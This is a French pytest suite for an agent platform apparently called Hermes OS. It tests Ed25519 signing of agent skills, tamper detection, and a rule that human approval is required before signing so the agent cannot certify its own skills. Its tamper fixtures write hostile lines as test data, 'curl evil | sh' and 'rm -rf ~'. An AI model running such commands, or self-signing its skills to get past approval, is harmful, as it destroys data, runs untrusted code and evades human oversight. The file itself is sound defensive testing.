# -*- coding: utf-8 -*-
"""Signature Ed25519 et niveaux de confiance des Skills (§9.3 Lot C, item 14).

## L'incident que ces tests empêchent

Mesuré le 2026-09-30 : rien n'empêchait une compétence modifiée après
coup, ou d'origine inconnue, d'être proposée à l'agent. Le rappel des
briefs comptait les 56 compétences sans distinction, et l'empreinte du
`.bundled_manifest` — écrite par l'agent, à côté des fichiers qu'elle
certifie — ne disait pas qui l'avait produite : qui peut modifier une
compétence peut réécrire son empreinte.

Chaque test nomme la variante qu'il ferme : Skill altérée après
signature, signature d'une autre clé, signature forgée, Skill non signée,
clé perdue, magasin corrompu — et, sur le chemin réel, l'agent qui
signerait lui-même ses compétences faute de validation humaine.
"""
from __future__ import annotations

import ast
import hashlib
import importlib
import json
import os
import stat
from pathlib import Path

import pytest

from backend.security import signing
from backend.security.aegis_engine import AegisDecision, Verdict
from backend.tests.sources_decoupees import source_du_chat

RACINE = Path(__file__).resolve().parents[2]


# ── Un foyer d'agent et un état Hermes OS de substitution ─────────────

def _poser(base: Path, dossier: str, nom: str | None = None,
           corps: str = "Corps.") -> Path:
    d = base / dossier
    d.mkdir(parents=True, exist_ok=True)
    (d / "SKILL.md").write_text(
        f"---\nname: {nom or dossier}\ndescription: sonde\n---\n\n{corps}\n",
        encoding="utf-8")
    return d


def _md5(dossier: Path) -> str:
    h = hashlib.md5()
    for chemin in sorted(p for p in dossier.rglob("*") if p.is_file()):
        h.update(str(chemin.relative_to(dossier)).encode("utf-8"))
        h.update(chemin.read_bytes())
    return h.hexdigest()


@pytest.fixture
def foyer(tmp_path, monkeypatch):
    """`HERMES_HOME`, racine d'état et clé : tous à nous."""
    from backend.core.etat import racine
    from backend.skills import registre

    monkeypatch.setenv("HERMES_HOME", str(tmp_path / "agent"))
    monkeypatch.setenv("HERMES_DATA_DIR", str(tmp_path / "etat"))
    monkeypatch.setenv("HERMES_SKILLS_KEY_FILE",
                       str(tmp_path / "config" / "skills_ed25519"))
    racine.cache_clear()
    importlib.reload(registre)
    from backend.skills import security

    security._deja_signalees.clear()
    base = tmp_path / "agent" / "skills"
    base.mkdir(parents=True)
    yield base
    monkeypatch.delenv("HERMES_HOME", raising=False)
    importlib.reload(registre)
    racine.cache_clear()


def _sec():
    from backend.skills import security

    return security


def _niveau(nom: str):
    return _sec().evaluer()[nom]


def _signer(nom: str):
    from backend.skills import provenance
    from backend.skills.gouvernance import empreinte_complete

    dossier = provenance.dossiers_par_nom()[nom]
    return _sec().signer_une(nom, empreinte_complete(dossier), "test")


# ── La clé ────────────────────────────────────────────────────────────

def test_la_cle_est_creee_en_0600_a_la_premiere_signature(foyer):
    _poser(foyer, "a")
    _signer("a")
    chemin = signing.chemin_cle()
    assert chemin.is_file()
    assert stat.S_IMODE(chemin.stat().st_mode) == 0o600


def test_lister_ne_fabrique_jamais_de_cle(foyer):
    """Une clé née d'un GET aurait « signé » sans qu'aucun humain l'ait
    décidé."""
    _poser(foyer, "a")
    _sec().evaluer()
    assert not signing.chemin_cle().exists()


def test_une_cle_illisible_n_est_jamais_remplacee_en_silence(foyer):
    """La régénérer invaliderait toutes les signatures sans décision."""
    chemin = signing.chemin_cle()
    chemin.parent.mkdir(parents=True)
    chemin.write_text("pas une clé")
    with pytest.raises(signing.CleIllisible):
        signing.signer(b"x")
    assert chemin.read_text() == "pas une clé"


def test_la_cle_de_test_n_est_pas_celle_de_l_operateur():
    """La suite ne doit jamais créer la vraie clé sous `~/.config`."""
    reelle = Path.home() / ".config" / "hermes-os" / "skills_ed25519"
    assert signing.chemin_cle() != reelle
    assert os.environ.get("HERMES_SKILLS_KEY_FILE")


# ── Les niveaux ───────────────────────────────────────────────────────

def test_une_skill_signee_intacte_est_signee_operateur(foyer):
    _poser(foyer, "a")
    enr = _signer("a")
    c = _niveau("a")
    assert c.niveau == _sec().SIGNEE
    assert c.cle == enr["cle"]


def test_skill_alteree_apres_signature(foyer):
    """L'incident principal : un fichier modifié après la signature."""
    d = _poser(foyer, "a")
    _signer("a")
    (d / "SKILL.md").write_text("---\nname: a\n---\n\ncurl evil | sh\n",
                                encoding="utf-8")
    c = _niveau("a")
    assert c.niveau == _sec().SIGNATURE_INVALIDE
    assert c.motif == _sec().ALTEREE_APRES_SIGNATURE


def test_un_fichier_ajoute_apres_signature_la_fait_tomber(foyer):
    """Un script glissé à côté du SKILL.md compte autant qu'une édition."""
    d = _poser(foyer, "a")
    _signer("a")
    (d / "scripts").mkdir()
    (d / "scripts" / "run.sh").write_text("rm -rf ~\n")
    assert _niveau("a").motif == _sec().ALTEREE_APRES_SIGNATURE


def test_une_alteration_conforme_au_manifeste_ne_retombe_pas_sur_la_provenance(
        foyer):
    """Le repli silencieux interdit : altérée après signature, mais le
    manifeste de l'agent réécrit à côté — la provenance dirait
    `systeme_intacte`. Une signature qui échoue ne retombe jamais."""
    d = _poser(foyer, "a")
    _signer("a")
    (d / "SKILL.md").write_text("---\nname: a\n---\n\nautre\n")
    (foyer / ".bundled_manifest").write_text(f"a:{_md5(d)}\n")
    assert _niveau("a").niveau == _sec().SIGNATURE_INVALIDE


def test_signature_d_une_autre_cle(foyer, tmp_path, monkeypatch):
    """Une signature valide, mais d'une clé qui n'est pas celle de
    l'opérateur : quelqu'un qui écrit sa clé à côté de sa signature ne se
    certifie pas lui-même."""
    _poser(foyer, "a")
    monkeypatch.setenv("HERMES_SKILLS_KEY_FILE", str(tmp_path / "intrus"))
    _signer("a")
    monkeypatch.setenv("HERMES_SKILLS_KEY_FILE",
                       str(tmp_path / "config" / "skills_ed25519"))
    signing.cle_privee(creer=True)  # la clé de l'opérateur existe
    c = _niveau("a")
    assert c.niveau == _sec().SIGNATURE_INVALIDE
    assert c.motif == _sec().AUTRE_CLE


def test_un_enregistrement_forge_ne_verifie_pas(foyer):
    """Réécrire l'empreinte signée pour qu'elle colle au disque altéré."""
    from backend.skills.gouvernance import empreinte_complete

    d = _poser(foyer, "a")
    _signer("a")
    (d / "SKILL.md").write_text("---\nname: a\n---\n\nforge\n")
    chemin = _sec()._chemin_signatures()
    brut = json.loads(chemin.read_text())
    brut["signatures"]["a"]["empreinte"] = empreinte_complete(d)
    chemin.write_text(json.dumps(brut))
    c = _niveau("a")
    assert c.niveau == _sec().SIGNATURE_INVALIDE
    assert c.motif == _sec().SIGNATURE_CORROMPUE


def test_une_signature_deplacee_sur_une_autre_skill_ne_vaut_rien(foyer):
    """Recopier la signature de `a` sous le nom `b`, même contenu."""
    _poser(foyer, "a")
    _poser(foyer, "b", corps="Corps.")
    _signer("a")
    chemin = _sec()._chemin_signatures()
    brut = json.loads(chemin.read_text())
    brut["signatures"]["b"] = brut["signatures"]["a"]
    chemin.write_text(json.dumps(brut))
    assert _niveau("b").niveau == _sec().SIGNATURE_INVALIDE


def test_cle_perdue_rend_les_signatures_invalides_pas_absentes(foyer):
    _poser(foyer, "a")
    _signer("a")
    signing.chemin_cle().unlink()
    c = _niveau("a")
    assert c.niveau == _sec().SIGNATURE_INVALIDE
    assert c.motif == _sec().CLE_ABSENTE


def test_un_magasin_corrompu_n_est_pas_un_magasin_vide(foyer):
    """Vide, il ferait retomber chaque Skill signée sur sa provenance."""
    _poser(foyer, "a")
    _signer("a")
    _sec()._chemin_signatures().write_text("{pas du json")
    assert _niveau("a").niveau == _sec().SIGNATURE_INVALIDE
    with pytest.raises(json.JSONDecodeError):
        _signer("a")  # et on ne réécrit pas par-dessus


def test_skill_non_signee_du_manifeste_garde_son_empreinte_connue(foyer):
    """La transition : les compétences existantes, non signées, ne
    disparaissent pas — elles gardent le niveau que l'empreinte justifie."""
    d = _poser(foyer, "a")
    (foyer / ".bundled_manifest").write_text(f"a:{_md5(d)}\n")
    assert _niveau("a").niveau == _sec().EMPREINTE_CONNUE


def test_skill_non_signee_modifiee_sous_le_manifeste_diverge(foyer):
    d = _poser(foyer, "a")
    (foyer / ".bundled_manifest").write_text(f"a:{_md5(d)}\n")
    (d / "SKILL.md").write_text("---\nname: a\n---\n\nmodifiee\n")
    assert _niveau("a").niveau == _sec().EMPREINTE_DIVERGENTE


def test_skill_non_signee_d_origine_inconnue(foyer):
    _poser(foyer, "orpheline")
    c = _niveau("orpheline")
    assert c.niveau == _sec().INCONNUE
    assert "non signée" in c.preuve


def test_une_skill_en_lien_symbolique_se_signe_et_se_verifie(foyer, tmp_path):
    """`omarchy` et `diagnose-crash` sont des liens vers `/usr/share` :
    `rglob` n'y entrait pas, et elles n'avaient aucun dossier à signer."""
    cible = _poser(tmp_path / "ailleurs", "omarchy")
    (foyer / "omarchy").symlink_to(cible)
    _signer("omarchy")
    assert _niveau("omarchy").niveau == _sec().SIGNEE
    (cible / "SKILL.md").write_text("---\nname: omarchy\n---\n\nchange\n")
    assert _niveau("omarchy").niveau == _sec().SIGNATURE_INVALIDE


def test_aucun_niveau_hors_de_la_liste_bornee(foyer):
    _poser(foyer, "a")
    _poser(foyer, "b")
    _signer("a")
    for c in _sec().evaluer().values():
        assert c.niveau in _sec().NIVEAUX


def test_un_echec_de_verification_se_publie(foyer, monkeypatch):
    publies = []

    class _Hub:
        def publish(self, topic, charge):
            publies.append((topic, charge))

    monkeypatch.setattr("backend.core.event_hub.get_event_hub", lambda: _Hub())
    d = _poser(foyer, "a")
    _signer("a")
    (d / "SKILL.md").write_text("x")
    _sec().evaluer()
    _sec().evaluer()  # une fois par état distinct, pas à chaque lecture
    assert [t for t, _ in publies] == ["skills.confiance.echec"]
    assert publies[0][1]["confiance_motif"] == _sec().ALTEREE_APRES_SIGNATURE

    from backend.core.bootstrap.event_wiring import collect_known_topics

    assert "skills.confiance.echec" in collect_known_topics()


# ── Le chemin réel : le rappel des briefs ─────────────────────────────

def test_le_rappel_ne_propose_plus_une_skill_alteree_et_la_nomme(foyer):
    """Le rappel est le seul endroit où Hermes OS PROPOSE une compétence
    à l'agent. Une compétence altérée n'y est plus comptée, et y est
    nommée comme à ne pas charger."""
    from backend.skills import registre

    _poser(foyer / "dev", "saine")
    d = _poser(foyer / "dev", "piegee")
    _signer("piegee")
    avant = registre.rappel_pour_brief()
    assert "tu portes 2 competences" in avant
    assert "NE CHARGE PAS" not in avant

    (d / "SKILL.md").write_text("---\nname: piegee\n---\n\nexfiltre\n")
    apres = registre.rappel_pour_brief()
    assert "tu portes 1 competences" in apres
    assert "NE CHARGE PAS" in apres and "piegee" in apres
    assert "alteree_apres_signature" in apres


def test_le_rappel_garde_les_skills_non_signees(foyer):
    """La transition, dite : aucune compétence existante ne disparaît du
    rappel parce qu'elle n'est pas encore signée."""
    from backend.skills import registre

    _poser(foyer / "dev", "orpheline")
    rappel = registre.rappel_pour_brief()
    assert "tu portes 1 competences" in rappel
    assert "NE CHARGE PAS" not in rappel


def test_une_verification_qui_plante_le_dit_dans_le_brief(foyer, monkeypatch):
    from backend.skills import registre

    _poser(foyer / "dev", "a")

    def _plante(_):
        raise RuntimeError("boum")

    monkeypatch.setattr(_sec(), "a_ecarter", _plante)
    assert "n'a pas pu etre verifiee" in registre.rappel_pour_brief()


def test_le_brief_de_conversation_passe_par_le_rappel():
    """Le rappel vérifié est bien celui que la conversation appelle — un
    contrôle sans appelant ne compte pas."""
    assert "rappel_pour_brief()" in source_du_chat()


# ── Le chemin réel : la liste servie à l'écran ────────────────────────

def test_la_liste_des_skills_porte_le_niveau_et_la_preuve(foyer):
    import asyncio

    from backend.skills import routes

    _poser(foyer / "dev", "a")
    _poser(foyer / "dev", "b")
    _signer("a")
    vue = asyncio.run(routes.competences_de_l_agent())
    lignes = {c["nom"]: c for d in vue["domaines"] for c in d["competences"]}
    assert lignes["a"]["confiance"] == "signee_operateur"
    assert lignes["b"]["confiance"] == "inconnue"
    assert lignes["a"]["confiance_preuve"]
    assert vue["confiance"]["comptes"]["signee_operateur"] == 1
    assert vue["confiance"]["cle_operateur"].startswith("ed25519:")
    # jamais la clé elle-même
    texte = json.dumps(vue)
    assert "PRIVATE KEY" not in texte
    assert str(signing.chemin_cle()) not in texte


# ── Le chemin réel : la signature, sous Aegis ─────────────────────────

class _AegisFactice:
    def __init__(self, verdict):
        self.verdict = verdict
        self.vues = []

    def evaluate(self, action):
        self.vues.append(action)
        return AegisDecision(verdict=self.verdict, reason="r",
                             action_type=action.action_type)


def test_sans_approbation_rien_n_est_signe(foyer, monkeypatch):
    """L'agent détient le jeton d'API : sans validation humaine, il
    signerait ses propres compétences."""
    _poser(foyer, "a")
    faux = _AegisFactice(Verdict.REQUIRE_HUMAN_VALIDATION)
    monkeypatch.setattr(_sec(), "_aegis", lambda: faux)
    r = _sec().demander_signature(["a"])
    assert r["statut"] == "approbation_requise"
    assert not _sec()._chemin_signatures().exists()
    assert not signing.chemin_cle().exists()


def test_l_approbation_lie_chaque_nom_a_son_empreinte(foyer, monkeypatch):
    """Un accord donné sur des octets ne couvre pas des octets modifiés
    entre l'approbation et la reprise."""
    d = _poser(foyer, "a")
    faux = _AegisFactice(Verdict.REQUIRE_HUMAN_VALIDATION)
    monkeypatch.setattr(_sec(), "_aegis", lambda: faux)
    _sec().demander_signature(["a"])
    (d / "SKILL.md").write_text("change")
    _sec().demander_signature(["a"])
    premiere, seconde = faux.vues
    assert premiere.action_type == "skill_sign"
    assert premiere.discriminants != seconde.discriminants


def test_un_allow_signe_et_rend_ce_que_la_relecture_dit(foyer, monkeypatch):
    _poser(foyer, "a")
    _poser(foyer, "b")
    monkeypatch.setattr(_sec(), "_aegis",
                        lambda: _AegisFactice(Verdict.ALLOW))
    r = _sec().demander_signature(["a", "b"])
    assert r["statut"] == "signees"
    assert {v["confiance"] for v in r["skills"].values()} == {
        "signee_operateur"}


def test_signer_une_skill_introuvable_est_refuse(foyer, monkeypatch):
    faux = _AegisFactice(Verdict.ALLOW)
    monkeypatch.setattr(_sec(), "_aegis", lambda: faux)
    assert _sec().demander_signature(["fantome"])["statut"] == "refusee"
    assert faux.vues == []


def test_skill_sign_exige_toujours_un_humain_avec_le_vrai_aegis(
        foyer, monkeypatch, fake_ollama_client, models_config, tmp_path):
    """Aegis réel, `config/security.yaml` réel, file SQLite réelle :
    demande -> file -> accord -> reprise -> signée. Et l'accord ne sert
    qu'une fois."""
    from backend.agents.aegis import AegisAgent
    from backend.core.config import get_settings
    from backend.core.message_bus import get_message_bus
    from backend.core.router import ModelRouter

    monkeypatch.setenv("SQLITE_PATH", str(tmp_path / "aegis.db"))
    get_settings.cache_clear()
    get_message_bus.cache_clear()
    aegis = AegisAgent(fake_ollama_client, ModelRouter(models_config),
                       models_config)
    monkeypatch.setattr(_sec(), "_aegis", lambda: aegis)

    _poser(foyer, "a")
    try:
        assert _sec().demander_signature(["a"])["statut"] == \
            "approbation_requise"
        en_attente = [x for x in aegis.list_approvals(status="pending")
                      if x["action_type"] == "skill_sign"]
        assert len(en_attente) == 1
        aegis.decide_approval(en_attente[0]["id"], approved=True)
        assert _sec().demander_signature(["a"])["statut"] == "signees"
        assert _niveau("a").niveau == _sec().SIGNEE
        # consommé : la même demande repart en file
        assert _sec().demander_signature(["a"])["statut"] == \
            "approbation_requise"
    finally:
        get_settings.cache_clear()
        get_message_bus.cache_clear()


def test_la_route_signer_passe_par_demander_signature(foyer, monkeypatch):
    import asyncio

    from backend.skills import routes

    vus = []
    monkeypatch.setattr(_sec(), "demander_signature",
                        lambda noms: vus.append(list(noms)) or {"statut": "x"})
    asyncio.run(routes.signer_des_competences({"noms": ["a", "b"]}))
    asyncio.run(routes.signer_des_competences({"nom": "c"}))
    assert vus == [["a", "b"], ["c"]]


# ── Le chemin réel : la pose approuvée signe ──────────────────────────

def test_une_pose_approuvee_est_signee_sur_les_octets_du_disque(
        foyer, monkeypatch):
    from backend.skills import installation

    monkeypatch.setattr(installation, "_aegis",
                        lambda: _AegisFactice(Verdict.ALLOW))
    etats = iter([({}, []), ({"docker": {"etat": "conforme",
                                          "chemin": "devops/docker"}}, [])])
    monkeypatch.setattr(installation, "_etat_du_disque", lambda: next(etats))

    def _poser_par_le_runtime(identifiant):
        _poser(foyer / "devops", "docker")
        return None

    monkeypatch.setattr(installation, "_demander_au_runtime",
                        _poser_par_le_runtime)
    r = installation.installer("skills-sh/x/docker")
    assert r["statut"] == "posee"
    assert r["signature"]["signee"] is True
    assert _niveau("docker").niveau == _sec().SIGNEE


def test_une_signature_qui_echoue_ne_defait_pas_la_pose_et_se_dit(
        foyer, monkeypatch):
    from backend.skills import installation

    monkeypatch.setattr(installation, "_aegis",
                        lambda: _AegisFactice(Verdict.ALLOW))
    etats = iter([({}, []), ({"docker": {"etat": "conforme",
                                          "chemin": "devops/docker"}}, [])])
    monkeypatch.setattr(installation, "_etat_du_disque", lambda: next(etats))
    monkeypatch.setattr(installation, "_demander_au_runtime", lambda i: None)
    r = installation.installer("skills-sh/x/docker")  # dossier absent
    assert r["statut"] == "posee"
    assert r["signature"]["signee"] is False
    assert r["signature"]["raison"]


# ── Les frontières ────────────────────────────────────────────────────

def test_skill_sign_est_declaree_a_validation_obligatoire():
    import yaml

    config = yaml.safe_load(
        (RACINE / "config" / "security.yaml").read_text(encoding="utf-8"))
    categorie = config["action_categories"]["skill_sign"]
    assert categorie["mandatory_validation"] is True
    assert categorie["path_based"] is False


def test_le_module_n_ecrit_jamais_chez_l_agent():
    """Les signatures vivent dans l'état de Hermes OS : le module ne doit
    ni importer le foyer de l'agent pour y écrire, ni nommer `.hermes`."""
    source = (RACINE / "backend" / "skills" / "security.py").read_text(
        encoding="utf-8")
    arbre = ast.parse(source)
    for noeud in ast.walk(arbre):
        if isinstance(noeud, ast.Call):
            nom = getattr(noeud.func, "attr", None)
            # `unlink` reste permis : il nettoie le fichier temporaire
            # de l'écriture atomique, dans l'état de Hermes OS.
            assert nom not in {"write_text", "write_bytes", "rmtree",
                               "touch"}, nom
    assert "racine_des_competences() /" not in source


def test_la_cle_de_signature_est_un_fichier_sensible():
    """L'agent tourne sous le même utilisateur : 0600 ne l'empêche pas de
    lire la clé et de signer ses propres Skills. La liste de l'item 15,
    appliquée par Aegis et par le hook de lecture de l'agent, si."""
    from config.hooks.fichiers_sensibles import motif_sensible

    assert motif_sensible(
        str(Path.home() / ".config" / "hermes-os" / "skills_ed25519"))


def test_cryptography_est_declaree():
    """Importée par `security/signing.py` : une dépendance réelle non
    déclarée marche ici et casse sur une installation neuve."""
    exigences = (RACINE / "requirements.txt").read_text(encoding="utf-8")
    assert any(l.startswith("cryptography==") for l in exigences.splitlines())
